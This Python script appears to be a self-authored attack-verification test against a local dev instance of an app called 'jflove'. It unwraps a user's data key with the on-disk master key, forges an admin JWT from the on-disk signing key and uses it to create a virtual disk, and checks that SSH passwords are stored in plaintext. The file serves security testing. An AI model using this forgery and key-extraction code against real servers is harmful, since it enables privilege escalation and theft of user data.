#!/usr/bin/env python3
"""v1.11.4 全端攻击验证重做 — 服务端磁盘攻击（主密钥 / JWT 私钥 / SSH 明文凭据）。

本轮重新编写，只读取工作区 `jflove-db/`（开发/测试环境）与临时库，不触碰 jflove-prod.db。
"""
import base64
import json
import os
import sqlite3
import sys
import time
import uuid

import requests
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec, utils as asym_utils
from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey, X25519PublicKey
from cryptography.hazmat.primitives.ciphers.aead import ChaCha20Poly1305
from cryptography.hazmat.primitives.kdf.hkdf import HKDF

ROOT = "/home/tanjun/文档/code/jflove"
sys.path.insert(0, ROOT + "/jflove-server")
from src.utils import keyring_crypto  # noqa: E402

SERVER = "http://127.0.0.1:8989"
DB = "/tmp/jflove-verify.db"
OUT = "/tmp/jfattack2"
RESULTS = []


def record(name, ok, detail):
    RESULTS.append({"check": name, "ok": bool(ok), "detail": detail})
    print(f"CHECK {name} {'OK' if ok else 'FAIL'} {detail}", flush=True)


def b64e(b):
    return base64.b64encode(b).decode()


def b64d(s):
    return base64.b64decode(s)


class Session:
    def __init__(self):
        priv = X25519PrivateKey.generate()
        pub = b64e(priv.public_key().public_bytes(
            serialization.Encoding.Raw, serialization.PublicFormat.Raw))
        r = requests.post(SERVER + "/api/v1/auth/key-exchange",
                          json={"client_public_key": pub}, timeout=20).json()
        self.key = HKDF(algorithm=hashes.SHA256(), length=32, salt=b"jflove-v1",
                        info=b"").derive(
            priv.exchange(X25519PublicKey.from_public_bytes(b64d(r["server_public_key"]))))
        self.sid = r["session_id"]

    def send(self, method, path, obj):
        nonce = os.urandom(12)
        ct = ChaCha20Poly1305(self.key).encrypt(nonce, json.dumps(obj, ensure_ascii=False).encode(), None)
        env = {"nonce": b64e(nonce), "ciphertext": b64e(ct)}
        r = requests.request(method, SERVER + path, headers={"X-Session-ID": self.sid}, json=env, timeout=60)
        data = r.json()
        try:
            pt = json.loads(ChaCha20Poly1305(self.key).decrypt(
                b64d(data["nonce"]), b64d(data["ciphertext"]), None))
        except Exception:  # noqa: BLE001
            pt = data
        return r.status_code, pt

    def login(self, username, password):
        code, data = self.send("POST", "/api/v1/auth/login", {"username": username, "password": password})
        return data


def b64url(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def forge_jwt(pem_path, payload):
    key = serialization.load_pem_private_key(open(pem_path, "rb").read(), password=None)
    header = {"alg": "ES256", "typ": "JWT"}
    si = b64url(json.dumps(header, separators=(",", ":")).encode()) + "." + \
        b64url(json.dumps(payload, separators=(",", ":")).encode())
    der = key.sign(si.encode(), ec.ECDSA(hashes.SHA256()))
    r, s = asym_utils.decode_dss_signature(der)
    return si + "." + b64url(r.to_bytes(32, "big") + s.to_bytes(32, "big"))


def main():
    out = {}
    # 1) 主密钥文件 + 解 DB 里用户 wrapped_dek
    mk = ROOT + "/jflove-db/master-key.pem"
    st = os.stat(mk)
    con = sqlite3.connect(DB)
    wrapped = con.execute("SELECT wrapped_dek FROM users WHERE id=3").fetchone()[0]
    dek = keyring_crypto.unwrap_dek(wrapped, 3)
    # 与主动 MITM 拿到的 DEK 对比（由抓包文件独立得出）
    mitm_dek = None
    try:
        for line in open(OUT + "/capture_active_18202.jsonl", encoding="utf-8"):
            d = json.loads(line)
            if d.get("kind") == "active_mitm_plaintext_response" and "dek" in (d.get("plaintext") or {}):
                mitm_dek = d["plaintext"]["dek"]
    except FileNotFoundError:
        pass
    record("server_master_key", True,
           f"master-key.pem mode={oct(st.st_mode & 0o777)} size={st.st_size} "
           f"unwrap_dek(user3)={dek} mitm_dek_match={mitm_dek == dek}")
    out["unwrapped_dek"] = dek
    out["mitm_dek"] = mitm_dek
    con.close()

    # 2) 用 JWT 私钥自签 admin 令牌（sub=1, ver 从 DB 读）
    con = sqlite3.connect(DB)
    admin = con.execute("SELECT id,username,role,token_version FROM users WHERE id=1").fetchone()
    con.close()
    now = int(time.time())
    payload = {"sub": str(admin[0]), "username": admin[1], "role": admin[2],
               "ver": int(admin[3]), "iat": now, "exp": now + 3600}
    forged = forge_jwt(ROOT + "/jflove-db/jwt-signing-key.pem", payload)
    s = Session()
    name = "FORGED-FROM-DISK-" + str(int(time.time()))
    code, data = s.send("POST", "/api/v1/virtual-disks",
                        {"token": forged, "name": name, "real_path": "/tmp"})
    record("server_jwt_private_key", code == 200 and "id" in data,
           f"forged_admin_jwt_create_disk status={code} data={str(data)[:120]} name={name}")
    out["forged_jwt_name"] = name

    # 3) SSH 凭据明文落库（经正规 API 创建连接，再读 DB 原文）
    v = Session()
    login = v.login("vmtest", "Vm@Test1234")
    token = login.get("token", "")
    probe = "SSH-PLAINTEXT-PROBE-" + uuid.uuid4().hex[:12]
    code, data = v.send("POST", "/api/v1/ssh/connections/create", {
        "token": token, "name": "redo-ssh-" + uuid.uuid4().hex[:6],
        "host": "127.0.0.1", "port": 22, "username": "probe",
        "auth_type": "password", "password": probe,
    })
    con = sqlite3.connect(DB)
    row = con.execute("SELECT id, password FROM ssh_connections WHERE password=?", (probe,)).fetchone()
    con.close()
    record("ssh_password_plaintext_db", code == 200 and row is not None,
           f"create_status={code} row_found={row is not None} probe={probe}")
    out["ssh_probe"] = probe

    json.dump({"time": time.strftime("%Y-%m-%d %H:%M:%S"), "results": RESULTS, **out},
              open(OUT + "/server_disk_attack_result.json", "w", encoding="utf-8"),
              ensure_ascii=False, indent=1)
    failed = [r for r in RESULTS if not r["ok"]]
    print(f"SUMMARY total={len(RESULTS)} fail={len(failed)}")
    return 0 if not failed else 1


if __name__ == "__main__":
    sys.exit(main())
